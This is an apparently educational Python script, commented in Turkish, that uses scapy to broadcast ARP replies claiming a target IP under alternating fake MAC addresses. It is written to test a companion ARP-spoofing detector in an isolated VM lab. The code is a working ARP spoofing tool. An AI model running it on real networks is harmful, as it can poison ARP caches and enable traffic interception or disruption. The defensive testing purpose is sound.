"""
Auto_SiperCELL - ARP Sahteciliği SALDIRI SİMÜLASYONU (SADECE TEST AMAÇLI)

ÖĞRENME NOTU:
Bu script, kendi izole test ağımızda (VM'ler arası Host-Only ağ) ARP
sahteciliğini SİMÜLE etmek için yazıldı. Gerçekte var olmayan bir "hedef"
IP adresi (örn. bir ağ geçidiymiş gibi davranan 192.168.56.50) için, art
arda gönderilen ARP cevaplarında FARKLI MAC adresleri iddia ederek klasik
bir "kimliğimi değiştiriyorum" saldırgan davranışını taklit eder.

arp_watch.py'nin canli_izle() fonksiyonu, tam olarak bunu dinleyip
yakalamak için yazılmıştı -- bu script onun "gerçek saldırgan" tarafını
oynuyor.

GÜVENLİK UYARISI: SADECE kendi kontrolünüzdeki izole bir test ağında
çalıştırın. Başkasına ait bir ağda ARP paketi göndermek ciddi bir
yetkisiz erişim/saldırı teşkil eder ve yasal sonuçları olabilir.
"""

import sys
import time

from scapy.all import ARP, Ether, sendp


def arp_cevabi_gonder(hedef_ip: str, sahte_mac: str, arayuz: str) -> None:
    """
    Bir ARP CEVABI (op=2, 'is-at') paketi oluşturup ağa yayınlar:
    "Ben hedef_ip'yim, ve MAC adresim sahte_mac" der.
    """
    paket = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2,
        psrc=hedef_ip,
        hwsrc=sahte_mac,
    )
    sendp(paket, iface=arayuz, verbose=False)


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Kullanım: sudo python3 arp_saldiri_uret.py <arayuz> <hedef_ip>")
        print("Örnek:    sudo python3 arp_saldiri_uret.py enp0s3 192.168.56.50")
        sys.exit(1)

    arayuz = sys.argv[1]
    hedef_ip = sys.argv[2]

    # İki farklı sahte MAC arasında gidip geliyoruz -- gerçek cihaz ile
    # saldırganın MAC'i arasında "çekişen" bir ARP tablosunu taklit eder.
    mac_listesi = ["AA:AA:AA:AA:AA:AA", "EE:EE:EE:EE:EE:EE"]

    print(f"{hedef_ip} için sahte ARP cevapları gönderiliyor (Ctrl+C ile durdurun)...")

    i = 0
    try:
        while True:
            mac = mac_listesi[i % 2]
            arp_cevabi_gonder(hedef_ip, mac, arayuz)
            print(f"  ARP cevabı gönderildi: {hedef_ip} -> {mac}")
            i += 1
            time.sleep(3.0)
    except KeyboardInterrupt:
        print("\nDurduruldu.")
